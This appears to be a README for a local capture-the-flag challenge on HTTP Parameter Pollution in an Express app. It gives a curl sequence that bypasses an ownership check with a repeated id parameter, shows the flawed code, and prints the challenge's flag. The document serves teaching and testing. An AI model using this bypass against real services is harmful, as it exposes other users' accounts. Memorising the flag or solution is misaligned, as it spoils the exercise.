# Parameter-Based Bypass — Hard

**Category:** 05-idor
**Flag:** `FLAG{param_bypass_hard_ok}`

## Objective

Classic HTTP Parameter Pollution: repeat the `id` query parameter and
watch two layers of the same endpoint disagree about which one wins.

## Run

```bash
./run.sh   # port 13303
```

## Curl

```bash
REG=$(curl -s -X POST http://localhost:13303/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}')
TOKEN=$(curl -s -X POST http://localhost:13303/login -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")
MYID=$(echo "$REG" | python3 -c "import sys,json;print(json.load(sys.stdin)['id'])")

curl -s "http://localhost:13303/api/accounts/lookup?id=$MYID&id=1" -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
// ownership check — re-parses the raw query string itself
const claimed = new URLSearchParams(rawQuery).get('id');   // returns the FIRST id= value

// route handler — reads Express's own req.query.id
if (Array.isArray(id)) id = id[id.length - 1];              // 🚨 takes the LAST id= value
```

Send `?id=<your id>&id=1`: the ownership check's own parser reads the
first value (yours, so it passes), while the handler's parser — fed by
Express's `qs`, which turns a repeated key into an array — reads the
last one (the victim's). Two layers of the same request, two different
ideas of "the" value.
